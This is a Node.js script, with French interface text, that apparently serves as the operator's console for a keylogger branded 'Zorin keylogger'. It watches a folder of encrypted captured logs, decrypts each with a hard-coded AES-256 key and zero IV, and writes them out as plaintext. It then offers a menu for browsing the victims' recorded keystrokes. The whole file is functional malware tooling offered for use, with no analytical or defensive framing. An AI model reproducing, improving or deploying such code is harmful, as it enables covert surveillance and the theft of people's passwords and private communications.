const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const readline = require('readline');

const ENCRYPTED_DIR = './encrypted-logs';
const CLEAR_DIR = './clear-logs';
const AES_KEY = Buffer.from('2b7e151628aed2a6abf7158809cf4f3c762e7160f38b4da56a784d9045190cfe', 'hex');
const ALGORITHM = 'aes-256-cbc';

const fileHashes = new Map();
let clearLogs = [];
let viewMode = false;
let currentViewIndex = -1;

[ENCRYPTED_DIR, CLEAR_DIR].forEach(dir => {
    if (!fs.existsSync(dir)) {
        fs.mkdirSync(dir, { recursive: true });
    }
});

function hexToAscii(hex) {
    let str = '';
    for (let i = 0; i < hex.length; i += 2) {
        const code = parseInt(hex.substr(i, 2), 16);
        if (code > 0) str += String.fromCharCode(code);
    }
    return str;
}

function convertFilename(hexFilename) {
    const nameWithoutExt = hexFilename.replace('.logse', '');
    const asciiName = hexToAscii(nameWithoutExt);
    
    const cleanName = asciiName.replace(/[\/\\]/g, '-');
    
    return cleanName + '.txt';
}

function getFileHash(filepath) {
    try {
        const content = fs.readFileSync(filepath);
        return crypto.createHash('md5').update(content).digest('hex');
    } catch (err) {
        return null;
    }
}

function decryptFile(inputPath, outputPath) {
    try {
        const encryptedData = fs.readFileSync(inputPath);
        let offset = 0;
        const chunks = [];

        const iv = Buffer.alloc(16, 0);

        while (offset < encryptedData.length) {
            if (offset + 4 > encryptedData.length) break;

            const encLen = encryptedData.readUInt32LE(offset);
            offset += 4;

            if (encLen === 0) continue;
            if (offset + encLen > encryptedData.length) break;

            const encryptedChunk = encryptedData.slice(offset, offset + encLen);
            offset += encLen;

            if (encryptedChunk.length === 0) continue;

            const decipher = crypto.createDecipheriv(ALGORITHM, AES_KEY, iv);
            decipher.setAutoPadding(true);
            
            let decrypted = decipher.update(encryptedChunk);
            decrypted = Buffer.concat([decrypted, decipher.final()]);
            
            chunks.push(decrypted);
        }

        const decryptedData = Buffer.concat(chunks);
        fs.writeFileSync(outputPath, decryptedData);
        
        return true;
    } catch (err) {
        console.error(`Erreur de déchiffrement pour ${inputPath}:`, err.message);
        return false;
    }
}

function processLogFile(filename) {
    const inputPath = path.join(ENCRYPTED_DIR, filename);
    const outputFilename = convertFilename(filename);
    const outputPath = path.join(CLEAR_DIR, outputFilename);

    const currentHash = getFileHash(inputPath);
    if (!currentHash) return;

    const previousHash = fileHashes.get(filename);
    
    if (previousHash === currentHash) {
        return;
    }

    console.log(`\n[${new Date().toLocaleTimeString()}] Traitement: ${filename} -> ${outputFilename}`);
    
    if (decryptFile(inputPath, outputPath)) {
        fileHashes.set(filename, currentHash);
        updateClearLogsList();
        console.log(`✓ Déchiffrement réussi: ${outputFilename}`);
        if (!viewMode) displayLogsList();
    }
}

function updateClearLogsList() {
    try {
        const files = fs.readdirSync(CLEAR_DIR)
            .filter(f => f.endsWith('.txt'))
            .sort();
        clearLogs = files;
    } catch (err) {
        clearLogs = [];
    }
}

function displayLogsList() {
    console.clear();
    console.log('═══════════════════════════════════════');
    console.log('     Zorin keylogger - CLEAR LOGS      ');
    console.log('═══════════════════════════════════════\n');
    
    if (clearLogs.length === 0) {
        console.log('Aucun log déchiffré disponible.\n');
    } else {
        clearLogs.forEach((log, index) => {
            console.log(`[${index}] ${log}`);
        });
        console.log('\n');
    }
    
    console.log('Commandes:');
    console.log('  - Entrez un numéro pour afficher le log');
    console.log('  - "refresh" pour rafraîchir la liste');
    console.log('  - "quit" pour quitter\n');
    console.log('═══════════════════════════════════════');
}

function displayLogContent(index) {
    if (index < 0 || index >= clearLogs.length) {
        console.log('Index invalide!');
        return;
    }

    const filename = clearLogs[index];
    const filepath = path.join(CLEAR_DIR, filename);

    console.clear();
    console.log('═══════════════════════════════════════');
    console.log(`  LOG: ${filename}`);
    console.log('═══════════════════════════════════════\n');

    try {
        const content = fs.readFileSync(filepath, 'utf8');
        console.log(content);
    } catch (err) {
        console.log(`Erreur de lecture: ${err.message}`);
    }

    console.log('\n═══════════════════════════════════════');
    console.log('Tapez "exit" pour revenir à la liste');
    console.log('═══════════════════════════════════════');
}

function watchEncryptedDir() {
    console.log('Scan initial du répertoire encrypted-logs...');
    try {
        const files = fs.readdirSync(ENCRYPTED_DIR);
        files.filter(f => f.endsWith('.logse')).forEach(processLogFile);
    } catch (err) {
        console.error('Erreur lors du scan initial:', err.message);
    }

    fs.watch(ENCRYPTED_DIR, (eventType, filename) => {
        if (filename && filename.endsWith('.logse')) {
            setTimeout(() => processLogFile(filename), 100);
        }
    });

    console.log('\nSurveillance active du répertoire encrypted-logs...\n');
}

function setupCLI() {
    const rl = readline.createInterface({
        input: process.stdin,
        output: process.stdout,
        prompt: '> '
    });

    updateClearLogsList();
    displayLogsList();

    rl.on('line', (input) => {
        const cmd = input.trim().toLowerCase();

        if (viewMode) {
            if (cmd === 'exit') {
                viewMode = false;
                currentViewIndex = -1;
                displayLogsList();
            }
            rl.prompt();
            return;
        }

        if (cmd === 'quit' || cmd === 'exit') {
            console.log('Arrêt du service...');
            process.exit(0);
        } else if (cmd === 'refresh') {
            updateClearLogsList();
            displayLogsList();
        } else {
            const index = parseInt(cmd);
            if (!isNaN(index)) {
                viewMode = true;
                currentViewIndex = index;
                displayLogContent(index);
            } else {
                console.log('Commande non reconnue. Tapez un numéro, "refresh" ou "quit".');
            }
        }

        rl.prompt();
    });

    rl.prompt();
}

console.log('═══════════════════════════════════════');
console.log('   Service de déchiffrement de logs');
console.log('═══════════════════════════════════════\n');
console.log(`Répertoire chiffré: ${ENCRYPTED_DIR}`);
console.log(`Répertoire clair: ${CLEAR_DIR}\n`);

watchEncryptedDir();
setupCLI();